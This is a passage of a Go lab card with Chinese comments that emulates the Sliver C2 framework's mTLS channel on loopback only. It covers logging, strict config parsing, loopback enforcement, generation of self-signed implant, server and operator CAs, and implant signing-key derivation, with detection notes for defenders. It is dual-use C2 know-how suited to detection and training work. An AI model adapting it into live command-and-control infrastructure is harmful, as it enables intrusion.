	case "E_PERM", "E_AUTH":
		return 4
	default:
		return 2
	}
}

// truncateBytes：按字节截断文本到上限，避免日志或 msg 超过 D02 约定长度；不保证截断处 UTF-8 完整。
func truncateBytes(s string, max int) string {
	if len(s) <= max {
		return s
	}
	return s[:max]
}

// jsonEscape：按 RFC 8259 转义日志字符串中的引号、反斜杠与控制字符；UTF-8 多字节原样保留。
func jsonEscape(s string) string {
	var out strings.Builder
	for _, r := range s {
		switch r {
		case '"':
			out.WriteString("\\\"")
		case '\\':
			out.WriteString("\\\\")
		case '\n':
			out.WriteString("\\n")
		case '\r':
			out.WriteString("\\r")
		case '\t':
			out.WriteString("\\t")
		default:
			// 其余控制字符转为 \u00XX，可见字符与 UTF-8 多字节原样写入
			if r < 0x20 {
				fmt.Fprintf(&out, "\\u%04x", r)
			} else {
				out.WriteRune(r)
			}
		}
	}
	return out.String()
}

// utcNow：取系统时钟生成 RFC 3339 UTC 毫秒时间戳（带 Z），避免本地时区偏移。
func utcNow() string {
	return time.Now().UTC().Format("2006-01-02T15:04:05.000Z")
}

// logEvent：按 D02 第 4 节向 stderr 写一行 JSON Lines；低于 gLogLevel 的事件直接丢弃。
// 输入为级别名、事件名、会话/任务 ID、rc、msg 与可选 err/remote/bytes/duration_ms（不适用传空串或 -1）。
func logEvent(level, event, sessionID, taskID string, rc int, msg, errText, remote string, bytesLen, durMs int) {
	lv := levelOf(level)
	// 非法级别名或低于阈值的日志不输出，避免格式错误或噪声
	if lv < 0 || lv < gLogLevel {
		return
	}
	// 固定字段按 D02 4.1 拼装；component 全卡固定为 sliver-mtls-lab
	line := "{\"ts\":\"" + utcNow() + "\",\"level\":\"" + level +
		"\",\"component\":\"sliver-mtls-lab\",\"event\":\"" + event +
		"\",\"session_id\":\"" + jsonEscape(sessionID) + "\",\"task_id\":\"" + jsonEscape(taskID) +
		"\",\"rc\":" + strconv.Itoa(rc) + ",\"msg\":\"" + jsonEscape(truncateBytes(msg, 256)) + "\""
	// 可选字段仅在适用时出现，不写 null 占位
	if errText != "" {
		line += ",\"err\":\"" + jsonEscape(truncateBytes(errText, 256)) + "\""
	}
	if remote != "" {
		line += ",\"remote_addr\":\"" + jsonEscape(truncateBytes(remote, 96)) + "\""
	}
	if bytesLen >= 0 {
		line += ",\"bytes\":" + strconv.Itoa(bytesLen)
	}
	if durMs >= 0 {
		line += ",\"duration_ms\":" + strconv.Itoa(durMs)
	}
	// 互斥锁保证并发 goroutine 写入时整行不交错
	logMu.Lock()
	defer logMu.Unlock()
	fmt.Fprintln(os.Stderr, line+"}")
}
```

条件：见卡头前提；本段另需 `stderr` 可写；日志写失败不影响退出码，日志不含私钥、证书 PEM、令牌或原始载荷。
检测/噪声：无独立行为，随主流程（配置、监听、连接、注册、客户端与操作员流程）触发；日志为本程序自产记录而非系统遥测。

### 3. 严格 JSON 解析与配置文件读取

本段实现 `parseStrictObject` 与 `loadConfigFile`：先用 `utf8.Valid`、BOM 与 1 MiB 上限检查原始字节，再用 `encoding/json.Decoder` 的 token 流要求顶层为对象、拒绝重复键与尾随内容，最后把每个顶层字段保存为 `json.RawMessage` 供合并阶段按类型解析。默认配置不存在时跳过文件层并记 WARN；显式指定不存在归 `E_ARG`，权限被拒归 `E_PERM`。

```go
// mTLS会话与证书.go 第 3/13 段：严格 JSON 解析与配置文件读取
// parseStrictObject：校验并解析顶层 JSON 对象；输入原始字节，返回键到原始值映射。
// 失败分支：BOM、非 UTF-8、超 1 MiB、顶层非对象、重复键、语法错误或尾随内容均返回 error，调用方归 E_JSON。
func parseStrictObject(data []byte) (map[string]json.RawMessage, error) {
	// BOM 与非法 UTF-8 在 JSON 解析前拒绝，避免 encoding/json 静默替换字符
	if len(data) >= 3 && data[0] == 0xEF && data[1] == 0xBB && data[2] == 0xBF {
		return nil, errors.New("UTF-8 BOM not allowed")
	}
	if len(data) > maxConfigBytes {
		return nil, errors.New("config exceeds 1 MiB")
	}
	if !utf8.Valid(data) {
		return nil, errors.New("invalid UTF-8")
	}
	dec := json.NewDecoder(bytes.NewReader(data))
	dec.UseNumber()
	// 首个 token 必须是对象的左花括号，数组/标量/空文件都拒绝
	tok, err := dec.Token()
	if err != nil {
		return nil, err
	}
	if d, ok := tok.(json.Delim); !ok || d != '{' {
		return nil, errors.New("top-level must be object")
	}
	out := make(map[string]json.RawMessage)
	for dec.More() {
		// 键必须是字符串，重复键按 E_JSON 拒绝
		kt, err := dec.Token()
		if err != nil {
			return nil, err
		}
		key, ok := kt.(string)
		if !ok {
			return nil, errors.New("object key must be string")
		}
		if _, dup := out[key]; dup {
			return nil, fmt.Errorf("duplicate key %q", key)
		}
		// 值先按 RawMessage 保留语法，字段类型在四层合并阶段按字段校验
		var raw json.RawMessage
		if err := dec.Decode(&raw); err != nil {
			return nil, err
		}
		out[key] = raw
	}
	// 消费对象右花括号，并要求其后只剩空白（下一次 Token 返回 io.EOF）
	if _, err := dec.Token(); err != nil {
		return nil, err
	}
	if _, err := dec.Token(); err != io.EOF {
		return nil, errors.New("trailing content")
	}
	return out, nil
}

// loadConfigFile：读取 JSON 配置文件；explicit 为真时文件缺失归 E_ARG，为假时缺失跳过文件层。
// 失败分支：权限拒绝 E_PERM，读文件其他错误 E_INTERNAL，解析/编码/超限错误 E_JSON。
func loadConfigFile(path string, explicit bool) (map[string]json.RawMessage, error) {
	data, err := os.ReadFile(path)
	if err != nil {
		if errors.Is(err, os.ErrNotExist) {
			// 显式 --config 或 CSKF_CONFIG 必须存在；默认 ./cskf.json 缺失只记 WARN 并跳过
			if explicit {
				return nil, newErr(1, "E_ARG", "explicit config not found")
			}
			logEvent("WARN", "config.load", "", "", 0, "default config missing; skipped",
				"E_NOT_FOUND: default ./cskf.json absent", "", -1, -1)
			return map[string]json.RawMessage{}, nil
		}
		if errors.Is(err, os.ErrPermission) {
			return nil, newErr(4, "E_PERM", "config read denied")
		}
		return nil, newErr(2, "E_INTERNAL", "config open failed")
	}
	if len(data) > maxConfigBytes {
		return nil, newErr(3, "E_JSON", "config exceeds 1 MiB")
	}
	obj, err := parseStrictObject(data)
	if err != nil {
		return nil, newErr(3, "E_JSON", err.Error())
	}
	return obj, nil
}
```

条件：见卡头前提；本段为本地文件读取与内存 JSON 解析，默认配置缺失时仅记 WARN；显式配置不存在时退出 1，不进入网络或证书操作。
检测/噪声：读取 `cskf.json` 属普通文件访问；解析阶段不发网络请求、不创建证书、不读取私钥内容。

### 4. 命令行解析、四层配置合并与靶场边界校验

本段由 `parseArgs` 解析命令行显式项与失败分支开关，再由 `resolveConfig` 按 `命令行 > CSKF_* 环境变量 > JSON 字段 > 默认值` 合并配置：字符串字段要求 JSON 为字符串，数值字段要求 JSON 为数字，类型不符归 `E_VERIFY`、越界归 `E_ARG`；合并后统一校验回环主机、根目录不含 `..`、端口范围、日志级别、模式与目标，并在 `server` 模式禁止两个监听端口相同。

```go
// mTLS会话与证书.go 第 4/13 段：命令行解析、四层配置合并与靶场边界校验
// cliValues：保存命令行显式值；values 的键与 JSON 字段名一致，布尔开关单独记录。
type cliValues struct {
	values          map[string]string
	configPath      string
	explicitConfig  bool
	legacyNoPreface bool
	badSignature    bool
	unknownKey      bool
}

// usage：向 stdout 打印本卡命令行用法与四层配置优先级说明，无输入/返回值。
func usage() {
	fmt.Printf("Sliver mTLS C2 lab (R-C2X-75) - loopback lab only, no real target\n" +
		"  --config <file>            JSON config (CLI > CSKF_* env > JSON > default)\n" +
		"  --mode <mode>              server|client|selftest (default server)\n" +
		"  --target <target>          client target: implant|operator (default implant)\n" +
		"  --c2-host <host>           loopback host: 127.0.0.1|::1|localhost\n" +
		"  --mtls-port <port>         implant mTLS port 1..65535 (default 8888)\n" +
		"  --sliver-root-dir <dir>    lab material dir (default ./sliver-lab-root)\n" +
		"  --operator-port <port>     operator TLS listener 1..65535 (default 31337)\n" +
		"  --log-level <LEVEL>        DEBUG|INFO|WARN|ERROR\n" +
		"  --legacy-no-preface        client sends non-MUX/1 bytes (server warns and rejects)\n" +
		"  --bad-signature            client tampers the 74-byte raw signature\n" +
		"  --unknown-key              client signs with an unregistered key id\n" +
		"  --selftest                 read-only self-test; no listener, no network, no root-dir writes\n" +
		"  --help                     print this message\n")
}

// parseArgs：顺序解析 argv；未知参数、缺值归 E_ARG，--help 打印用法后退出 0。
func parseArgs(args []string) (*cliValues, error) {
	c := &cliValues{values: map[string]string{}}
	for i := 0; i < len(args); i++ {
		a := args[i]
		// need 读取下一个参数值；缺少值时返回 E_ARG
		need := func() (string, error) {
			if i+1 >= len(args) {
				return "", newErr(1, "E_ARG", "missing value for "+a)
			}
			i++
			return args[i], nil
		}
		switch a {
		case "--help":
			usage()
			os.Exit(0)
		case "--selftest":
			c.values["mode"] = "selftest"
		case "--legacy-no-preface":
			c.legacyNoPreface = true
		case "--bad-signature":
			c.badSignature = true
		case "--unknown-key":
			c.unknownKey = true
		case "--config":
			v, err := need()
			if err != nil {
				return nil, err
			}
			c.configPath = v
			c.explicitConfig = true
		case "--mode":
			v, err := need()
			if err != nil {
				return nil, err
			}
			c.values["mode"] = v
		case "--target":
			v, err := need()
			if err != nil {
				return nil, err
			}
			c.values["target"] = v
		case "--c2-host":
			v, err := need()
			if err != nil {
				return nil, err
			}
			c.values["c2_host"] = v
		case "--mtls-port":
			v, err := need()
			if err != nil {
				return nil, err
			}
			c.values["mtls_port"] = v
		case "--sliver-root-dir":
			v, err := need()
			if err != nil {
				return nil, err
			}
			c.values["sliver_root_dir"] = v
		case "--operator-port":
			v, err := need()
			if err != nil {
				return nil, err
			}
			c.values["operator_port"] = v
		case "--log-level":
			v, err := need()
			if err != nil {
				return nil, err
			}
			c.values["log_level"] = v
		default:
			return nil, newErr(1, "E_ARG", "unknown argument: "+a)
		}
	}
	return c, nil
}

// isLoopbackHost：判断主机是否为本机回环写法；实验程序只接受 127.0.0.1、::1 与 localhost。
func isLoopbackHost(host string) bool {
	h := strings.ToLower(strings.TrimSpace(host))
	return h == "127.0.0.1" || h == "::1" || h == "localhost"
}

// hasParentDir：检查路径是否含 .. 段，避免实验材料写出工作目录或指向真实 Sliver 目录旁路。
func hasParentDir(p string) bool {
	for _, part := range strings.FieldsFunc(p, func(r rune) bool { return r == '/' || r == '\\' }) {
		if part == ".." {
			return true
		}
	}
	return false
}
```
```go

// resolveConfig：完成四层配置合并与校验，返回 Config 或带 D02 短码的 cardError。
func resolveConfig(args []string) (*Config, error) {
	cli, err := parseArgs(args)
	if err != nil {
		return nil, err
	}
	// 配置路径：--config > CSKF_CONFIG > 默认 ./cskf.json；CLI 或环境变量任一存在即视为显式配置
	cfgPath := defaultConfigPath
	if envCfg := os.Getenv("CSKF_CONFIG"); envCfg != "" {
		cfgPath = envCfg
		cli.explicitConfig = true
	}
	if cli.configPath != "" {
		cfgPath = cli.configPath
		cli.explicitConfig = true
	}
	js := map[string]json.RawMessage{}
	if cli.explicitConfig {
		js, err = loadConfigFile(cfgPath, true)
		if err != nil {
			return nil, err
		}
	} else if _, statErr := os.Stat(cfgPath); statErr == nil {
		// 默认配置存在才解析；不存在则直接跳过文件层
		js, err = loadConfigFile(cfgPath, false)
		if err != nil {
			return nil, err
		}
	} else if !errors.Is(statErr, os.ErrNotExist) {
		return nil, newErr(4, "E_PERM", "config stat denied")
	}
	// 未知字段只记数量告警，不打印字段值；已知字段名与配置键表一致
	known := map[string]bool{
		"c2_host": true, "mtls_port": true, "sliver_root_dir": true, "log_level": true,
		"operator_port": true, "mode": true, "target": true,
	}
	unknown := 0
	for k := range js {
		if !known[k] {
			unknown++
		}
	}
	if unknown > 0 {
		logEvent("WARN", "config.load", "", "", 0, fmt.Sprintf("unknown config fields ignored: %d", unknown), "", "", -1, -1)
	}
	var firstErr error
	// pickStr：按 CLI > 环境变量 > JSON 字符串 > 默认值取值；JSON 非字符串记 E_VERIFY
	pickStr := func(key, env, def string) string {
		if firstErr != nil {
			return def
		}
		if v, ok := cli.values[key]; ok {
			return v
		}
		if v := os.Getenv(env); v != "" {
			return v
		}
		if raw, ok := js[key]; ok {
			if len(raw) == 0 || raw[0] != '"' {
				firstErr = newErr(3, "E_VERIFY", key+" must be a string")
				return def
			}
			var s string
			if err := json.Unmarshal(raw, &s); err != nil {
				firstErr = newErr(3, "E_JSON", "bad string field "+key)
				return def
			}
			return s
		}
		return def
	}
	// pickUint：按同一优先级取无符号整数；解析失败 E_VERIFY、类型不符 E_VERIFY、越界 E_ARG
	pickUint := func(key, env string, def, lo, hi uint64) uint64 {
		if firstErr != nil {
			return def
		}
		var text string
		switch {
		case cli.values[key] != "":
			text = cli.values[key]
		case os.Getenv(env) != "":
			text = os.Getenv(env)
		default:
			if raw, ok := js[key]; ok {
				if len(raw) == 0 || raw[0] == '"' {
					firstErr = newErr(3, "E_VERIFY", key+" must be a number")
					return def
				}
				var n uint64
				if err := json.Unmarshal(raw, &n); err != nil {
					firstErr = newErr(3, "E_VERIFY", "invalid integer "+key)
					return def
				}
				if n < lo || n > hi {
					firstErr = newErr(1, "E_ARG", key+" out of range")
					return def
				}
				return n
			}
			return def
		}
		n, err := strconv.ParseUint(text, 10, 64)
		if err != nil {
			firstErr = newErr(3, "E_VERIFY", "invalid integer "+key)
			return def
		}
		if n < lo || n > hi {
			firstErr = newErr(1, "E_ARG", key+" out of range")
			return def
		}
		return n
	}
	// 依次合并所有字段；firstErr 只在首次失败时写入，后续调用直接返回默认值
	host := pickStr("c2_host", "CSKF_C2_HOST", defaultC2Host)
	rootDir := pickStr("sliver_root_dir", "CSKF_SLIVER_ROOT_DIR", defaultSliverRootDir)
	logLevel := pickStr("log_level", "CSKF_LOG_LEVEL", defaultLogLevel)
	mode := pickStr("mode", "CSKF_MODE", "server")
	target := pickStr("target", "CSKF_TARGET", "implant")
	mtlsPort := pickUint("mtls_port", "CSKF_MTLS_PORT", uint64(defaultMTLSPort), 1, 65535)
	operatorPort := pickUint("operator_port", "CSKF_OPERATOR_PORT", uint64(defaultOperatorPort), 1, 65535)
	if firstErr != nil {
		return nil, firstErr
	}
	// 合并后的语义与安全边界校验，全部在进入网络/证书操作前完成
	if !isLoopbackHost(host) {
		return nil, newErr(1, "E_ARG", "c2_host must be loopback (127.0.0.1, ::1, localhost)")
	}
	if len(rootDir) == 0 || len(rootDir) > 260 || hasParentDir(rootDir) {
		return nil, newErr(1, "E_ARG", "sliver_root_dir invalid (1..260 chars, no '..')")
	}
	if levelOf(logLevel) < 0 {
		return nil, newErr(1, "E_ARG", "log_level must be DEBUG/INFO/WARN/ERROR")
	}
	if mode != "server" && mode != "client" && mode != "selftest" {
		return nil, newErr(1, "E_ARG", "mode must be server/client/selftest")
	}
	if target != "implant" && target != "operator" {
		return nil, newErr(1, "E_ARG", "target must be implant/operator")
	}
	if mode == "server" && uint16(mtlsPort) == uint16(operatorPort) {
		return nil, newErr(1, "E_ARG", "mtls_port and operator_port must differ in server mode")
	}
	return &Config{
		Host: host, MTLSPort: uint16(mtlsPort), SliverRootDir: rootDir, LogLevel: logLevel,
		Mode: mode, Target: target, OperatorPort: uint16(operatorPort),
		LegacyNoPreface: cli.legacyNoPreface, BadSignature: cli.badSignature, UnknownKey: cli.unknownKey,
	}, nil
}
```

条件：见卡头前提；本段只读写参数、环境变量与可选 JSON 文件，不创建目录、不读证书、不发网络请求；`--help` 直接退出 0。
检测/噪声：无独立网络或系统改动；环境变量只在当前进程内读取，不写用户级或系统级环境；`config.load` WARN 只含未知字段数量。

### 5. 自签实验 CA、叶证书与材料加载

本段实现 `<SLIVER_ROOT_DIR>` 下的实验证书材料：`ensureCA` 生成或加载 `mtls-implant-ca`（验证植入体客户端证书）、`mtls-server-ca`（签发服务端证书，对应上游 `MtlsServerCA`）与 `operator-ca`（对应 `OperatorCA`）三个 ECDSA P-256 自签 CA；`ensureLeaf` 生成或加载服务端/客户端叶证书（服务端证书带 `127.0.0.1`、`::1`、`localhost` SAN 与 `serverAuth`，客户端证书带 `clientAuth`）。服务端 `ensureMaterial` 创建目录、证书并写 `logs/`、`db/`；客户端 `loadClientMaterial` 只读加载，不修改材料。

```go
// mTLS会话与证书.go 第 5/13 段：自签实验 CA、叶证书与材料加载
// materialPaths：<SLIVER_ROOT_DIR> 下的固定子目录；certs/ 存 PEM，logs/ 存审计，db/ 存构建记录。
type materialPaths struct {
	Root  string
	Certs string
	Logs  string
	DB    string
}

// newPaths：由根目录拼出四个路径，不创建目录；调用方按模式决定是否创建。
func newPaths(root string) materialPaths {
	return materialPaths{
		Root:  root,
		Certs: filepath.Join(root, "certs"),
		Logs:  filepath.Join(root, "logs"),
		DB:    filepath.Join(root, "db"),
	}
}

// writePEM：把 DER 编码为 PEM 写入指定路径并按 perm 设置权限；返回读写错误。
func writePEM(path, blockType string, der []byte, perm os.FileMode) error {
	data := pem.EncodeToMemory(&pem.Block{Type: blockType, Bytes: der})
	if err := os.WriteFile(path, data, perm); err != nil {
		return err
	}
	// 显式 chmod，避免受 umask 影响导致私钥可被其他用户读取
	return os.Chmod(path, perm)
}

// loadPEMCert：读取并解析 CERTIFICATE PEM；输入文件路径，返回证书或解析/读取错误。
func loadPEMCert(path string) (*x509.Certificate, error) {
	data, err := os.ReadFile(path)
	if err != nil {
		return nil, err
	}
	block, _ := pem.Decode(data)
	// 只接受单个 CERTIFICATE 块，拒绝空文件或错误块类型
	if block == nil || block.Type != "CERTIFICATE" {
		return nil, fmt.Errorf("invalid PEM certificate: %s", filepath.Base(path))
	}
	cert, err := x509.ParseCertificate(block.Bytes)
	if err != nil {
		return nil, err
	}
	return cert, nil
}

// loadPEMKey：读取 PKCS#8 PRIVATE KEY PEM 并转换为 ECDSA 私钥；失败返回 error。
func loadPEMKey(path string) (*ecdsa.PrivateKey, error) {
	data, err := os.ReadFile(path)
	if err != nil {
		return nil, err
	}
	block, _ := pem.Decode(data)
	if block == nil {
		return nil, errors.New("invalid PEM key")
	}
	key, err := x509.ParsePKCS8PrivateKey(block.Bytes)
	if err != nil {
		return nil, err
	}
	ec, ok := key.(*ecdsa.PrivateKey)
	if !ok {
		return nil, errors.New("key is not ECDSA")
	}
	return ec, nil
}

// newSerial：生成 128 位随机证书序列号；失败返回 error 供上层归 E_INTERNAL。
func newSerial() (*big.Int, error) {
	limit := new(big.Int).Lsh(big.NewInt(1), 128)
	return rand.Int(rand.Reader, limit)
}

// ensureCA：加载或生成自签 ECDSA P-256 CA；输入目录、文件基名与 CN，返回证书与私钥。
// 失败分支：已有文件解析失败或非 CA 归 E_VERIFY，生成/写文件失败归 E_INTERNAL/E_PERM。
func ensureCA(certsDir, base, cn string) (*x509.Certificate, *ecdsa.PrivateKey, error) {
	certPath := filepath.Join(certsDir, base+".crt")
	keyPath := filepath.Join(certsDir, base+".key")
	// 已存在时只校验并加载，不覆盖既有靶场 CA
	if _, err := os.Stat(certPath); err == nil {
		cert, err := loadPEMCert(certPath)
		if err != nil {
			return nil, nil, newErr(3, "E_VERIFY", err.Error())
		}
		key, err := loadPEMKey(keyPath)
		if err != nil {
			return nil, nil, newErr(3, "E_VERIFY", err.Error())
		}
		if !cert.IsCA {
			return nil, nil, newErr(3, "E_VERIFY", "CA certificate missing IsCA: "+base)
		}
		return cert, key, nil
	}
	// 生成新的 ECDSA P-256 CA 密钥与 30 天有效期模板
	key, err := ecdsa.GenerateKey(elliptic.P256(), rand.Reader)
	if err != nil {
		return nil, nil, newErr(2, "E_INTERNAL", "generate CA key failed")
	}
	serial, err := newSerial()
	if err != nil {
		return nil, nil, newErr(2, "E_INTERNAL", "generate CA serial failed")
	}
	now := time.Now().UTC()
	tmpl := &x509.Certificate{
		SerialNumber:          serial,
		Subject:               pkix.Name{CommonName: cn},
		NotBefore:             now.Add(-time.Minute),
		NotAfter:              now.Add(30 * 24 * time.Hour),
		IsCA:                  true,
		BasicConstraintsValid: true,
		KeyUsage:              x509.KeyUsageCertSign | x509.KeyUsageCRLSign,
	}
	// CA 自签：parent 与 template 相同，签名密钥用自身私钥
	der, err := x509.CreateCertificate(rand.Reader, tmpl, tmpl, &key.PublicKey, key)
	if err != nil {
		return nil, nil, newErr(2, "E_INTERNAL", "create CA certificate failed")
	}
	keyDER, err := x509.MarshalPKCS8PrivateKey(key)
	if err != nil {
		return nil, nil, newErr(2, "E_INTERNAL", "marshal CA key failed")
	}
	if err := os.MkdirAll(certsDir, 0700); err != nil {
		return nil, nil, newErr(4, "E_PERM", "create certs dir denied")
	}
	// 证书 0644 便于同机只读查看，私钥 0600 仅当前用户可用
	if err := writePEM(certPath, "CERTIFICATE", der, 0644); err != nil {
		return nil, nil, newErr(4, "E_PERM", "write CA certificate failed")
	}
	if err := writePEM(keyPath, "PRIVATE KEY", keyDER, 0600); err != nil {
		return nil, nil, newErr(4, "E_PERM", "write CA key failed")
	}
	cert, err := x509.ParseCertificate(der)
	if err != nil {
		return nil, nil, newErr(3, "E_VERIFY", "parse generated CA failed")
	}
	return cert, key, nil
}

// ensureLeaf：加载或生成由指定 CA 签发的叶证书；server 为真时加 serverAuth 与回环 SAN。
// 输入目录、基名、CN、CA 证书与私钥、角色标记，返回 tls.Certificate 或 E_VERIFY/E_PERM/E_INTERNAL。
func ensureLeaf(certsDir, base, cn string, caCert *x509.Certificate, caKey *ecdsa.PrivateKey, server bool) (tls.Certificate, error) {
	certPath := filepath.Join(certsDir, base+".crt")
	keyPath := filepath.Join(certsDir, base+".key")
	if _, err := os.Stat(certPath); err == nil {
		pair, err := tls.LoadX509KeyPair(certPath, keyPath)
		if err != nil {
			return tls.Certificate{}, newErr(3, "E_VERIFY", err.Error())
		}
		return pair, nil
	}
	key, err := ecdsa.GenerateKey(elliptic.P256(), rand.Reader)
	if err != nil {
		return tls.Certificate{}, newErr(2, "E_INTERNAL", "generate leaf key failed")
	}
	serial, err := newSerial()
	if err != nil {
		return tls.Certificate{}, newErr(2, "E_INTERNAL", "generate leaf serial failed")
	}
	now := time.Now().UTC()
	tmpl := &x509.Certificate{
		SerialNumber: serial,
		Subject:      pkix.Name{CommonName: cn},
		NotBefore:    now.Add(-time.Minute),
		NotAfter:     now.Add(30 * 24 * time.Hour),
		KeyUsage:     x509.KeyUsageDigitalSignature | x509.KeyUsageKeyEncipherment,
	}
	// 服务端证书需要回环 SAN 才能通过 Go 默认主机名校验；客户端证书只带 clientAuth
	if server {
		tmpl.ExtKeyUsage = []x509.ExtKeyUsage{x509.ExtKeyUsageServerAuth}
		tmpl.DNSNames = []string{"localhost"}
		tmpl.IPAddresses = []net.IP{net.ParseIP("127.0.0.1"), net.ParseIP("::1")}
	} else {
		tmpl.ExtKeyUsage = []x509.ExtKeyUsage{x509.ExtKeyUsageClientAuth}
	}
	der, err := x509.CreateCertificate(rand.Reader, tmpl, caCert, &key.PublicKey, caKey)
	if err != nil {
		return tls.Certificate{}, newErr(2, "E_INTERNAL", "create leaf certificate failed")
	}
	keyDER, err := x509.MarshalPKCS8PrivateKey(key)
	if err != nil {
		return tls.Certificate{}, newErr(2, "E_INTERNAL", "marshal leaf key failed")
	}
	certPEM := pem.EncodeToMemory(&pem.Block{Type: "CERTIFICATE", Bytes: der})
	keyPEM := pem.EncodeToMemory(&pem.Block{Type: "PRIVATE KEY", Bytes: keyDER})
	if err := writePEM(certPath, "CERTIFICATE", der, 0644); err != nil {
		return tls.Certificate{}, newErr(4, "E_PERM", "write leaf certificate failed")
	}
	if err := writePEM(keyPath, "PRIVATE KEY", keyDER, 0600); err != nil {
		return tls.Certificate{}, newErr(4, "E_PERM", "write leaf key failed")
	}
	pair, err := tls.X509KeyPair(certPEM, keyPEM)
	if err != nil {
		return tls.Certificate{}, newErr(3, "E_VERIFY", err.Error())
	}
	return pair, nil
}
```
```go

// ensureMaterial：服务端模式创建目录并加载或生成全部证书、服务器签名密钥与自有构建记录。
// 失败分支：目录/文件权限失败 E_PERM，证书或密钥解析失败 E_VERIFY，随机源失败 E_INTERNAL。
func ensureMaterial(cfg *Config) (*labMaterial, error) {
	p := newPaths(cfg.SliverRootDir)
	// 四个目录均按当前用户私有权限 0700 创建
	for _, d := range []string{p.Root, p.Certs, p.Logs, p.DB} {
		if err := os.MkdirAll(d, 0700); err != nil {
			return nil, newErr(4, "E_PERM", "create lab dir denied")
		}
	}
	implantCA, implantKey, err := ensureCA(p.Certs, "mtls-implant-ca", "sliver-lab-mtls-implant-ca")
	if err != nil {
		return nil, err
	}
	serverCA, serverKey, err := ensureCA(p.Certs, "mtls-server-ca", "sliver-lab-mtls-server-ca")
	if err != nil {
		return nil, err
	}
	operatorCA, operatorKey, err := ensureCA(p.Certs, "operator-ca", "sliver-lab-operator-ca")
	if err != nil {
		return nil, err
	}
	// 服务端证书由 MtlsServerCA 签发；植入体客户端证书由 MtlsImplantCA 签发；操作员证书由 OperatorCA 签发
	tlsServer, err := ensureLeaf(p.Certs, "mtls-server", "sliver-lab-mtls-server", serverCA, serverKey, true)
	if err != nil {
		return nil, err
	}
	implantClient, err := ensureLeaf(p.Certs, "implant-client", "cskf-lab-implant", implantCA, implantKey, false)
	if err != nil {
		return nil, err
	}
	operatorServer, err := ensureLeaf(p.Certs, "operator-server", "operator-server-lab", operatorCA, operatorKey, true)
	if err != nil {
		return nil, err
	}
	operatorClient, err := ensureLeaf(p.Certs, "operator-client", "operator-lab", operatorCA, operatorKey, false)
	if err != nil {
		return nil, err
	}
	// 服务器出站信封签名密钥（Ed25519，本地 raw 74 字节布局）与植入体构建记录
	signPriv, signPub, signKeyID, err := ensureEnvelopeServerKey(p.Certs)
	if err != nil {
		return nil, err
	}
	build, err := ensureBuildRecord(p.DB)
	if err != nil {
		return nil, err
	}
	return &labMaterial{
		ImplantCACert: implantCA, ServerCACert: serverCA, OperatorCACert: operatorCA,
		TLSServerCert: tlsServer, ImplantClientCert: implantClient,
		OperatorServerCert: operatorServer, OperatorClientCert: operatorClient,
		ServerSignPriv: signPriv, ServerSignPub: signPub, ServerSignKeyID: signKeyID, Build: build,
	}, nil
}

// loadClientMaterial：客户端模式只读加载材料，不生成或修改文件；缺少文件归 E_NOT_FOUND(1)，格式错归 E_VERIFY。
func loadClientMaterial(cfg *Config) (*labMaterial, error) {
	p := newPaths(cfg.SliverRootDir)
	if cfg.Target == "operator" {
		ca, err := loadPEMCert(filepath.Join(p.Certs, "operator-ca.crt"))
		if err != nil {
			return nil, newErr(1, "E_NOT_FOUND", "missing operator-ca.crt; start server mode first")
		}
		client, err := tls.LoadX509KeyPair(filepath.Join(p.Certs, "operator-client.crt"), filepath.Join(p.Certs, "operator-client.key"))
		if err != nil {
			return nil, newErr(1, "E_NOT_FOUND", "missing operator client certificate/key")
		}
		return &labMaterial{OperatorCACert: ca, OperatorClientCert: client}, nil
	}
	serverCA, err := loadPEMCert(filepath.Join(p.Certs, "mtls-server-ca.crt"))
	if err != nil {
		return nil, newErr(1, "E_NOT_FOUND", "missing mtls-server-ca.crt; start server mode first")
	}
	client, err := tls.LoadX509KeyPair(filepath.Join(p.Certs, "implant-client.crt"), filepath.Join(p.Certs, "implant-client.key"))
	if err != nil {
		return nil, newErr(1, "E_NOT_FOUND", "missing implant client certificate/key")
	}
	pub, keyID, err := loadEnvelopeServerPub(p.Certs)
	if err != nil {
		return nil, err
	}
	records, err := loadBuildRecords(p.DB)
	if err != nil {
		return nil, err
	}
	// 没有构建记录就无法派生植入体签名密钥，提示先启动 server 模式生成本地材料
	if len(records) == 0 {
		return nil, newErr(1, "E_NOT_FOUND", "no implant build record; start server mode first")
	}
	return &labMaterial{ServerCACert: serverCA, ImplantClientCert: client, ServerSignPub: pub, ServerSignKeyID: keyID, Build: records[0]}, nil
}
```

条件：见卡头前提；本段只在 `<SLIVER_ROOT_DIR>` 下创建/读取自签测试材料；测试私钥文件权限 0600，证书 0644；客户端模式要求先有一次 `server` 运行生成材料。
检测/噪声：首次生成会在 `<SLIVER_ROOT_DIR>/certs` 创建多个 PEM 文件、在 `db/` 创建 `implant_builds.jsonl`，可被 Sysmon 11（FileCreate）或文件审计看到；属测试准备噪声；私钥只写入 0600 文件，不进日志、抓包与提交记录。

### 6. 服务器签名密钥、植入体构建记录与 keyID 查表

本段实现信封签名所需的本地密码材料：`deriveImplantSigningKey` 按上游 `sha256("env-signing-v1:" + peerPrivateKey)` 派生 Ed25519 密钥对并计算 `keyID`（本卡用 `sha256(pub)` 前 8 字节小端代替上游 `blake2b.Sum256(pub)`）；`ensureBuildRecord`/`loadBuildRecords` 读写 `db/implant_builds.jsonl`；`lookupImplantSigKey` 先查 `sync.Map` 缓存再扫描构建记录；`ensureEnvelopeServerKey`/`loadEnvelopeServerPub` 管理服务器 raw 签名密钥；`signRawBuf`/`verifyRawSig` 按 74 字节布局生成并校验 raw 签名。

```go
// mTLS会话与证书.go 第 6/13 段：服务器签名密钥、植入体构建记录与 keyID 查表
// deriveImplantSigningKey：从构建记录的 PeerPrivateKey 派生 Ed25519 密钥对与 keyID。
// 失败分支：peerPrivateKey 为空返回错误；正常返回 keyID、公钥与私钥（用于客户端签名）。
func deriveImplantSigningKey(peerPrivateKey string) (uint64, ed25519.PublicKey, ed25519.PrivateKey, error) {
	if peerPrivateKey == "" {
		return 0, nil, nil, errors.New("[mtls] missing peer private key")
	}
	// 上游种子前缀固定 env-signing-v1:，拼上 PeerPrivateKey 后 SHA-256 作为 Ed25519 种子
	seed := sha256.Sum256([]byte(mtlsEnvelopeSigningSeedPrefix + peerPrivateKey))
	priv := ed25519.NewKeyFromSeed(seed[:])
	pub, ok := priv.Public().(ed25519.PublicKey)
	if !ok {
		return 0, nil, nil, errors.New("unexpected ed25519 public key type")
	}
	// 上游 keyID = binary.LittleEndian.Uint64(blake2b.Sum256(pub)[:8])；
	// 本实验用标准库 sha256 代替以免引入 x/crypto，仅影响 keyID 数值、不与真实 Sliver 构建互通。
